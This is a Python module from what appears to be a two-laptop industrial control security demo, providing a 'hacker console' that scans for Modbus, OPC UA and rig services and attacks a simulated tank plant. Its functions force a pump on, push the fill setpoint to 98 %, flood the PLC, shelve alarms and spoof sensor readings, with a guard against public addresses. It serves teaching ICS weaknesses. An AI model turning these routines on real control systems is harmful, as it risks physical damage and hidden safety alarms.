"""The hacker laptop: find the control system on the network and attack it, from a simple menu.

Two-laptop demo (same Wi-Fi):
    Control laptop:  python "FAULT OR ATTACK.py" --admin --modbus        (add --rig for the live rig)
                 or  python "FAULT OR ATTACK.py" --dcs --opcua-host 0.0.0.0   plus   --admin --opcua   (the DCS path)
    Hacker laptop:   python "FAULT OR ATTACK.py" --hacker 192.168.1.50   (the control laptop's Wi-Fi IP)

One laptop (practice): start the console, then  python "FAULT OR ATTACK.py" --hacker   (targets 127.0.0.1).

What it can do:
    Recon   find which control systems answer, read the tank PLC (Modbus has no login) and the DCS tags
    Modbus  force the pump ON, overfill the tank, flood the PLC   (needs the control laptop on --modbus)
    DCS     force the pump ON, overfill, silence the alarms       (needs the control laptop running --dcs;
                                                                  OPC UA actions need: python -m pip install asyncua)
    Rig     send a spoofed sensor reading                         (needs the control laptop on --rig)

Safety: the target must be this laptop (127.x.x.x) or a private-LAN address (your own Wi-Fi). Public internet
addresses are refused. Modbus and the rig link have no login by design; that is the weakness the demo shows,
not a licence to touch any system but your own control laptop, on a network you own.
"""

from __future__ import annotations

import http.client
import json
import socket
import time

from .modbus import protocol as mb
from .modbus.attacker import _flood, _is_loopback, allowed_target
from .modbus.lab import LOOPBACK_ATTACKER
from .opcua import DEFAULT_PORT as OPCUA_PORT, default_url

MODBUS_PORT = 5020
DECOY_PORT = 5021
RIG_PORT = 8810
ACTIONS = ("probe", "read", "pump-on", "pump-off", "overfill", "reset-fill", "flood",
           "dcs-read", "dcs-pump-on", "dcs-pump-off", "dcs-overfill", "dcs-reset-fill", "dcs-flood", "dcs-silence",
           "dcs-unsilence", "spoof", "auto")
DCS_ACTIONS = {"dcs-read": "browse", "dcs-pump-on": "pump-on", "dcs-pump-off": "pump-off",
               "dcs-overfill": "overfill", "dcs-reset-fill": "reset-fill", "dcs-flood": "flood",
               "dcs-silence": "silence", "dcs-unsilence": "unsilence"}


def _source_for(host: str) -> str | None:
    """On one laptop, come from 127.0.0.66 so the control system sees a different machine. Across the network the
    OS uses this laptop's own address."""
    return LOOPBACK_ATTACKER if _is_loopback(host) else None


def _check(host: str) -> None:
    if not allowed_target(host):
        raise ValueError(f"Refusing to attack {host!r}: give this laptop (127.x.x.x) or a private-LAN address "
                         "(e.g. 192.168.1.50). Public internet addresses are refused. Attack only your own control "
                         "laptop, on a network you own.")


# --- recon -----------------------------------------------------------------------
def _modbus_up(host: str, port: int, source_ip: str | None) -> bool:
    try:
        with mb.Client(host, port, source_ip, timeout=1.5) as c:
            c.read_input(0, 1)
        return True
    except OSError:
        return False


def _rig_up(host: str, port: int) -> bool:
    try:
        conn = http.client.HTTPConnection(host, port, timeout=1.5)
        conn.request("GET", "/rig")
        ok = conn.getresponse().status == 200
        conn.close()
        return ok
    except OSError:
        return False


def _dcs_up(host: str, port: int) -> bool:
    """Something listens on the OPC UA port (a plain TCP check: needs no OPC UA library)."""
    try:
        with socket.create_connection((host, port), timeout=1.5):
            return True
    except OSError:
        return False


def probe(host: str, say=print, modbus_port: int = MODBUS_PORT, decoy_port: int | None = None,
          rig_port: int = RIG_PORT, opcua_port: int = OPCUA_PORT) -> dict:
    _check(host)
    if decoy_port is None:
        decoy_port = modbus_port + 1
    src = _source_for(host)
    say(f"Looking for control systems on {host} ...")
    found = {"modbus": _modbus_up(host, modbus_port, src), "decoy": _modbus_up(host, decoy_port, src),
             "dcs": _dcs_up(host, opcua_port), "rig": _rig_up(host, rig_port)}
    say(f"  tank PLC (Modbus {modbus_port}): {'FOUND, no login needed' if found['modbus'] else 'no answer'}")
    say(f"  decoy PLC (Modbus {decoy_port}): {'answered (contacting it tips off the console)' if found['decoy'] else 'no answer'}")
    say(f"  DCS (OPC UA {opcua_port}):     {'FOUND: try 3) to read its tags' if found['dcs'] else 'no answer'}")
    say(f"  rig link (HTTP {rig_port}):     {'FOUND' if found['rig'] else 'no answer'}")
    if not any(found.values()):
        say("Nothing answered. Check the control laptop is running and on the same Wi-Fi, and the IP is right.")
    return found


def read_plc(host: str, port: int, say=print) -> None:
    src = _source_for(host)
    with mb.Client(host, port, src) as c:
        regs = c.read_input(0, 4)
        bits = c.read_discrete(0, 5)
        fill = c.read_holding(0)[0] / 10
    lvl = lambda r: "no reading" if r == mb.NO_READING else f"{r / 10:.1f} %"   # noqa: E731
    say(f"  level {lvl(regs[0])} | backup {lvl(regs[1])} | pump {'ON' if bits[0] else 'OFF'} | stops at {fill:.1f} %")
    say("  (we read all of that with no password: Modbus trusts anyone who can reach it.)")


# --- attacks ---------------------------------------------------------------------
def set_pump(host: str, port: int, on: bool, say=print) -> None:
    with mb.Client(host, port, _source_for(host)) as c:
        c.write_coil(0, on)
    if on:
        say("Forced the pump ON (coil 0 = 1). The controller still thinks it is OFF, so the tank keeps filling.")
    else:
        say("Released the pump (coil 0 = 0). It returns to the controller.")


def overfill(host: str, port: int, level: float = 98.0, say=print) -> None:
    with mb.Client(host, port, _source_for(host)) as c:
        c.write_register(0, int(level * 10))
    say(f"Raised the fill setpoint to {level:.0f} % (holding register 0). The controller obeys and nearly overfills.")


def reset_fill(host: str, port: int, level: float = 60.0, say=print) -> None:
    with mb.Client(host, port, _source_for(host)) as c:
        c.write_register(0, int(level * 10))
    say(f"Put the fill setpoint back to {level:.0f} %.")


def flood(host: str, port: int, seconds: float = 20.0, say=print) -> None:
    _flood(host, port, _source_for(host), seconds, say)


def dcs(action: str, host: str, opcua_port: int = OPCUA_PORT, level: float = 98.0, say=print,
        password: str | None = None, seconds: float = 20.0) -> bool:
    """An attack through the DCS over OPC UA (see opcua/attacker.py): read its tags, force the pump, overfill.
    Against a secured DCS it is refused (returns False). `password`: a stolen console password, to show that even
    then the account can only read."""
    from .opcua.attacker import run
    return run(DCS_ACTIONS.get(action, action), default_url(host, opcua_port), level=level, say=say,
               password=password, seconds=seconds)


def spoof_rig(host: str, level: float = 20.0, rig_port: int = RIG_PORT, say=print) -> None:
    """Send a fake sensor reading to the rig link, pretending the tank is at `level`."""
    src = _source_for(host)
    conn = http.client.HTTPConnection(host, rig_port, timeout=5, source_address=(src, 0) if src else None)
    try:
        conn.request("POST", "/rig", json.dumps({"level": level}), {"Content-Type": "application/json"})
        resp = conn.getresponse()
        data = json.loads(resp.read() or b"{}")
    finally:
        conn.close()
    if resp.status == 200 and data.get("ok"):
        say(f"The console ACCEPTED a fake level of {level:.0f} % (we were the first/only sender for this run).")
    else:
        say(f"The console REFUSED the fake reading ({data.get('error', '?')}): we are not the trusted rig, so it "
            "now counts us as an intruder writing to the plant, and raises ATTACK.")


def auto_demo(host: str, say=print, modbus_port: int = MODBUS_PORT, rig_port: int = RIG_PORT,
              hold: float = 15.0, opcua_port: int = OPCUA_PORT) -> None:
    say("=== Automatic attack demo ===")
    found = probe(host, say, modbus_port=modbus_port, rig_port=rig_port, opcua_port=opcua_port)
    if found["modbus"]:
        say("\nModbus: read the plant:")
        read_plc(host, modbus_port, say)
        say("\nModbus: force the pump on and hold it:")
        set_pump(host, modbus_port, True, say)
        time.sleep(hold)
        set_pump(host, modbus_port, False, say)
    if found["dcs"]:
        try:
            say("\nDCS: read its tags:")
            dcs("dcs-read", host, opcua_port, say=say)
            say("\nDCS: force the pump on through the DCS and hold it:")
            dcs("dcs-pump-on", host, opcua_port, say=say)
            time.sleep(hold)
            dcs("dcs-pump-off", host, opcua_port, say=say)
        except (OSError, RuntimeError, ValueError) as e:
            say(f"  DCS step skipped: {e}")
    if found["rig"]:
        say("\nRig: spoof a sensor reading on the rig link:")
        spoof_rig(host, 20.0, rig_port, say)
    say("\nWatch the control laptop: it should be showing ATTACK.")


def do(action: str, host: str, say=print, modbus_port: int = MODBUS_PORT, decoy_port: int | None = None,
       rig_port: int = RIG_PORT, level: float = 98.0, seconds: float = 20.0, opcua_port: int = OPCUA_PORT,
       opcua_password: str | None = None) -> None:
    """Run one action and return. Used by the menu, by --hacker ... --do, and by the tests."""
    _check(host)
    if decoy_port is None:
        decoy_port = modbus_port + 1
    if action == "probe":
        probe(host, say, modbus_port, decoy_port, rig_port, opcua_port)
    elif action in DCS_ACTIONS:
        dcs(action, host, opcua_port, level, say, opcua_password, seconds)
    elif action == "read":
        read_plc(host, modbus_port, say)
    elif action == "pump-on":
        set_pump(host, modbus_port, True, say)
    elif action == "pump-off":
        set_pump(host, modbus_port, False, say)
    elif action == "overfill":
        overfill(host, modbus_port, level, say)
    elif action == "reset-fill":
        reset_fill(host, modbus_port, say=say)
    elif action == "flood":
        flood(host, modbus_port, seconds, say)
    elif action == "spoof":
        spoof_rig(host, min(level, 25.0), rig_port, say)
    elif action == "auto":
        auto_demo(host, say, modbus_port, rig_port, opcua_port=opcua_port)
    else:
        raise ValueError(f"Unknown action {action!r}. Choose from {list(ACTIONS)}")


# --- interactive menu ------------------------------------------------------------
_MENU = """
============== HACKER CONSOLE ==============
 Target control system: {host}

 Recon
   1) Find the control systems (scan)
   2) Read the tank PLC (Modbus)
   3) Read the DCS tags (OPC UA)

 Modbus attacks (control laptop on --modbus)
   4) Force the pump ON
   5) Release the pump
   6) Overfill the tank (setpoint 98%)
   7) Put the setpoint back
   8) Flood the PLC (20 s)

 DCS attacks over OPC UA (control laptop running --dcs)
   9) Force the pump ON through the DCS
  10) Release the pump
  11) Overfill the tank (setpoint 98%)
  12) Put the setpoint back
  13) Flood the DCS (20 s)
  16) Silence the tank alarms (shelve them)
  17) Put the alarms back in service

 Rig attack (control laptop on --rig)
  14) Send a spoofed sensor reading

  15) Run the whole attack demo
   0) Quit
===========================================
Choose: """

_CHOICES = {"1": "probe", "2": "read", "3": "dcs-read", "4": "pump-on", "5": "pump-off", "6": "overfill",
            "7": "reset-fill", "8": "flood", "9": "dcs-pump-on", "10": "dcs-pump-off", "11": "dcs-overfill",
            "12": "dcs-reset-fill", "13": "dcs-flood", "14": "spoof", "15": "auto", "16": "dcs-silence",
            "17": "dcs-unsilence"}


def menu(host: str = "127.0.0.1", say=print, ask=input, modbus_port: int = MODBUS_PORT,
         decoy_port: int | None = None, rig_port: int = RIG_PORT, opcua_port: int = OPCUA_PORT,
         opcua_password: str | None = None) -> None:
    _check(host)
    if decoy_port is None:
        decoy_port = modbus_port + 1
    say(f"Hacker console ready. Target: {host}")
    say("Only ever point this at your own control laptop, on a network you own.")
    while True:
        try:
            choice = ask(_MENU.format(host=host)).strip()
        except (EOFError, KeyboardInterrupt):
            say("\nBye.")
            return
        if choice == "0":
            say("Bye.")
            return
        action = _CHOICES.get(choice)
        if action is None:
            say("  Pick a number from the menu.")
            continue
        try:
            do(action, host, say, modbus_port, decoy_port, rig_port, opcua_port=opcua_port,
               opcua_password=opcua_password)
        except (OSError, ValueError, RuntimeError) as e:
            say(f"  That didn't work: {e}")
